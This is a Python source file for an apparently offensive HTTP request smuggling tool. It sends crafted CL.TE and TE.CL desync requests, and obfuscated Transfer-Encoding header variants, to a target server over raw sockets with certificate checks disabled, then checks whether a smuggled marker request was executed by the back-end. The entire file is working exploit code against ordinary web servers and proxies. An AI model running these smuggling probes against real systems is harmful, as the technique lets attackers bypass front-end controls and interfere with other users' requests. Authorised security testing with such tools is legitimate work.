#!/usr/bin/env python3
"""offensive-request-smuggling - desync proof, not just detection.

CL.TE and TE.CL probes that smuggle a marker request and prove the back-end
executed it (the marker appears in a response on the same connection). Also
checks TE obfuscation acceptance and connection-state behaviour.
"""
import argparse
import os
import random
import socket
import ssl
import string
import sys
import time

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log


def marker():
    return "/mred-" + "".join(random.choice(string.ascii_lowercase) for _ in range(12))


def connect(host, port, tls, timeout):
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    s.settimeout(timeout)
    return s


def drain(s, timeout, settle=0.6):
    s.settimeout(timeout)
    buf = b""
    try:
        while True:
            chunk = s.recv(8192)
            if not chunk:
                break
            buf += chunk
            time.sleep(0.05)
    except socket.timeout:
        pass
    return buf


def cl_te(host, port, tls, timeout, path):
    """Front-end trusts Content-Length, back-end trusts Transfer-Encoding."""
    smug = f"GET {path} HTTP/1.1\r\nHost: {host}\r\nX-Mred: 1\r\n\r\n"
    body = "0\r\n\r\n" + smug
    req = (f"POST / HTTP/1.1\r\nHost: {host}\r\n"
           f"Content-Length: {len(body)}\r\n"
           f"Transfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n{body}")
    s = connect(host, port, tls, timeout)
    s.sendall(req.encode())
    time.sleep(0.35)
    s.sendall(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
    data = drain(s, timeout)
    s.close()
    return data, path


def te_cl(host, port, tls, timeout, path):
    """Front-end trusts TE, back-end trusts Content-Length."""
    smug = f"GET {path} HTTP/1.1\r\nHost: {host}\r\nX-Mred: 1\r\n\r\n"
    hexlen = f"{len(smug):x}"
    body = f"{hexlen}\r\n{smug}\r\n0\r\n\r\n"
    req = (f"POST / HTTP/1.1\r\nHost: {host}\r\n"
           f"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n"
           f"Connection: keep-alive\r\n\r\n{body}")
    s = connect(host, port, tls, timeout)
    s.sendall(req.encode())
    time.sleep(0.35)
    s.sendall(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
    data = drain(s, timeout)
    s.close()
    return data, path


def te_obfuscation(host, port, tls, timeout):
    """Varian header TE yang sering dilewatkan front-end."""
    variants = ["Transfer-Encoding: chunked",
                "Transfer-Encoding : chunked",
                "Transfer-Encoding: xchunked",
                "Transfer-Encoding:\tchunked",
                "Transfer-encoding: chunked",
                "Transfer-Encoding: chunked, identity"]
    hits = []
    for v in variants:
        body = "0\r\n\r\n"
        req = (f"POST / HTTP/1.1\r\nHost: {host}\r\n{v}\r\n"
               f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}")
        try:
            s = connect(host, port, tls, timeout)
            s.sendall(req.encode())
            data = drain(s, timeout)
            s.close()
            first = data.split(b"\r\n", 1)[0].decode("latin-1", "ignore")
            if "400" not in first and first:
                hits.append((v, first))
        except Exception:
            continue
    for v, line in hits:
        log.info(f"diterima: {v!r} -> {line}")
    return hits


def run(a):
    target = a.url.split("//")[-1].split("/")[0]
    tls = a.url.startswith("https")
    host = target.split(":")[0]
    port = int(target.split(":")[1]) if ":" in target else (443 if tls else 80)
    log.banner(f"smuggling {host}:{port} tls={tls}")

    results = {}
    for name, fn in (("CL.TE", cl_te), ("TE.CL", te_cl)):
        path = marker()
        data, path = fn(host, port, tls, a.timeout, path)
        hit = path.encode().split(b"/")[-1] in data or path.encode() in data
        n = data.count(b"HTTP/1.")
        results[name] = {"responses": n, "proof": hit, "bytes": len(data)}
        if hit:
            log.ok(f"{name} TERBUKTI - marker {path} dieksekusi back-end")
        elif n >= 2:
            log.warn(f"{name} indikasi desync ({n} response), marker tidak terlihat")
        else:
            log.info(f"{name} tidak terindikasi ({n} response, {len(data)}b)")
        if a.raw:
            log.raw(data[:600].decode("latin-1", "ignore"))

    log.info("cek obfuscation Transfer-Encoding")
    results["te_obf"] = te_obfuscation(host, port, tls, a.timeout)

    if a.evidence:
        log.evidence(a.evidence, "smuggling.jsonl",
                     {"target": host, "result": {k: v for k, v in results.items()
                                                 if k != "te_obf"}})
    return 0


def add_args(p):
    p.add_argument("url")
    p.add_argument("--timeout", type=float, default=8)
    p.add_argument("--raw", action="store_true")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_request_smuggling", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
